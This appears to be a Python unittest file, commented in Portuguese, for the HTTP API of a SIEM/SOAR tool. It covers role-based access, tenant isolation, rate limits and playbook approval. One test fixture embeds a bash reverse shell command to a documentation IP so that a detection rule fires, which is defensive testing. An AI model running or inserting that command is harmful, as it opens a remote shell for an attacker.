"""Testes da API (pulados se o extra `api` ou o httpx2 nao estiverem instalados).

O starlette.testclient atual exige o pacote httpx2; o import fica protegido
para que a suite da API seja pulada (e nao reprove o CI) quando faltar.
"""
from __future__ import annotations

import unittest
from pathlib import Path

try:
    from fastapi.testclient import TestClient
    _HAS = True
except Exception:  # ImportError ou RuntimeError (httpx2 ausente)
    TestClient = None  # type: ignore[assignment]
    _HAS = False

from orisiem.detect.engine import Engine
from orisiem.detect.rule import load_rules
from orisiem.executions import ExecutionStore, PersistentRunner
from orisiem.models import Alert
from orisiem.pipeline import Pipeline
from orisiem.soar import ActionRegistry, Playbook, Step
from orisiem.store import Store
from orisiem.tenancy import parse_api_keys

RULES = Path(__file__).resolve().parents[1] / "rules"
KEYS = parse_api_keys(
    "chave-admin-1:t1:admin;chave-viewer-1:t1:viewer;chave-outro-1:t2:admin")
# evento que casa com a regra critica proc-shell-reversa-001
alertante = '{"@timestamp":"2026-12-26T12:00:00Z","process":{"command_line":' \
            '"bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"},' \
            '"user":{"name":"joao"}}'


def build_playbook() -> Playbook:
    """Playbook de teste com um passo que exige aprovacao."""
    return Playbook(
        id="pb-api", title="teste", trigger={},
        steps=(Step(id="s1", action="notify.log", params={"text": "{{ alert.title }}"}),
               Step(id="s2", action="notify.log", params={"text": "aprovar"},
                    requires_approval=True),
               Step(id="s3", action="notify.log", params={"text": "fim"})))


def build_registry() -> ActionRegistry:
    """Registro com a acao de teste usada pelo playbook."""
    registry = ActionRegistry(dry_run=True)
    registry.register("notify.log", lambda p: {"status": "ok"})
    return registry


@unittest.skipUnless(_HAS, "extra 'api' ou httpx2 nao instalado")
class TestApi(unittest.TestCase):
    """Fluxo HTTP com RBAC, isolamento por tenant e rate limit."""

    def setUp(self):
        """Cria app, store em memoria e cliente de teste."""
        from orisiem.api import create_app
        self.store = Store()
        self.client = TestClient(create_app(Pipeline(Engine(load_rules([RULES])),
                                                     self.store), self.store, KEYS))

    def test_healthz(self):
        """Endpoint de saude responde 200 sem autenticacao."""
        self.assertEqual(self.client.get("/healthz").status_code, 200)

    def test_chave_invalida(self):
        """Chave desconhecida recebe 401."""
        response = self.client.get("/v1/alerts", headers={"X-API-Key": "nao-existe"})
        self.assertEqual(response.status_code, 401)

    def test_ingest_e_isolamento(self):
        """Ingestao gera alerta e outro tenant nao enxerga o alerta."""
        response = self.client.post("/v1/ingest", json={"records": [alertante]},
                                    headers={"X-API-Key": "chave-admin-1"})
        self.assertEqual(response.status_code, 200)
        self.assertGreaterEqual(len(response.json()["alerts"]), 1)
        outro = self.client.get("/v1/alerts", headers={"X-API-Key": "chave-outro-1"})
        self.assertEqual(outro.json()["items"], [])

    def test_viewer_nao_cria_caso(self):
        """Viewer recebe 403 ao tentar criar caso."""
        response = self.client.post("/v1/cases", json={"title": "Caso teste"},
                                    headers={"X-API-Key": "chave-viewer-1"})
        self.assertEqual(response.status_code, 403)

    def test_rate_limit_por_chave(self):
        """Com limite configurado, a terceira chamada da mesma chave recebe 429."""
        from orisiem.api import create_app
        store = Store()
        client = TestClient(create_app(Pipeline(Engine(load_rules([RULES])), store),
                                       store, KEYS, rate_limit_per_minute=2))
        headers = {"X-API-Key": "chave-admin-1"}
        self.assertEqual(client.get("/v1/alerts", headers=headers).status_code, 200)
        self.assertEqual(client.get("/v1/alerts", headers=headers).status_code, 200)
        self.assertEqual(client.get("/v1/alerts", headers=headers).status_code, 429)

    def test_execucoes_sem_store_nao_montam_rotas(self):
        """Sem execution_store, as rotas de execucao nao existem (404)."""
        response = self.client.get("/v1/executions",
                                   headers={"X-API-Key": "chave-admin-1"})
        self.assertEqual(response.status_code, 404)


@unittest.skipUnless(_HAS, "extra 'api' ou httpx2 nao instalado")
class TestApiExecucoes(unittest.TestCase):
    """Execucao de playbook pela API: listar, detalhar e aprovar."""

    def setUp(self):
        """Cria app com execution_store, playbook e registro de acoes."""
        from orisiem.api import create_app
        self.store = Store()
        self.executions = ExecutionStore()
        self.playbook = build_playbook()
        self.registry = build_registry()
        self.client = TestClient(create_app(
            Pipeline(Engine(load_rules([RULES])), self.store), self.store, KEYS,
            execution_store=self.executions, playbooks=[self.playbook],
            registry=self.registry))
        runner = PersistentRunner(self.registry, self.executions, tenant_id="t1")
        alert = Alert(rule_id="r1", title="alerta", severity="high", event_ids=("e1",))
        self.execution = runner.start(self.playbook, alert)

    def test_lista_e_detalhe(self):
        """Listar e detalhar execucao do tenant."""
        headers = {"X-API-Key": "chave-admin-1"}
        lista = self.client.get("/v1/executions", headers=headers)
        self.assertEqual(lista.status_code, 200)
        self.assertEqual(len(lista.json()["items"]), 1)
        detalhe = self.client.get(f"/v1/executions/{self.execution['id']}",
                                  headers=headers)
        self.assertEqual(detalhe.status_code, 200)
        self.assertEqual(detalhe.json()["status"], "paused_approval")

    def test_execucao_de_outro_tenant_e_404(self):
        """Outro tenant nao ve nem aprova a execucao."""
        headers = {"X-API-Key": "chave-outro-1"}
        self.assertEqual(self.client.get(f"/v1/executions/{self.execution['id']}",
                                         headers=headers).status_code, 404)
        response = self.client.post(f"/v1/executions/{self.execution['id']}/approve",
                                    json={"step_id": "s2"}, headers=headers)
        self.assertEqual(response.status_code, 404)

    def test_viewer_nao_aprova(self):
        """Viewer (so leitura) recebe 403 ao aprovar."""
        response = self.client.post(
            f"/v1/executions/{self.execution['id']}/approve",
            json={"step_id": "s2"}, headers={"X-API-Key": "chave-viewer-1"})
        self.assertEqual(response.status_code, 403)

    def test_admin_aprova_e_retoma(self):
        """Aprovacao do passo retoma a execucao ate o fim e gera auditoria."""
        response = self.client.post(
            f"/v1/executions/{self.execution['id']}/approve",
            json={"step_id": "s2"}, headers={"X-API-Key": "chave-admin-1"})
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json()["status"], "ok")
        self.assertEqual(response.json()["trail"][-1]["step"], "s3")
        trilha = self.store.audit_trail("t1")
        self.assertTrue(any(item["action"] == "execution.approve" for item in trilha))

    def test_passo_desconhecido_e_400(self):
        """Passo que nao existe no playbook devolve 400."""
        response = self.client.post(
            f"/v1/executions/{self.execution['id']}/approve",
            json={"step_id": "zzz"}, headers={"X-API-Key": "chave-admin-1"})
        self.assertEqual(response.status_code, 400)


if __name__ == "__main__":
    unittest.main()
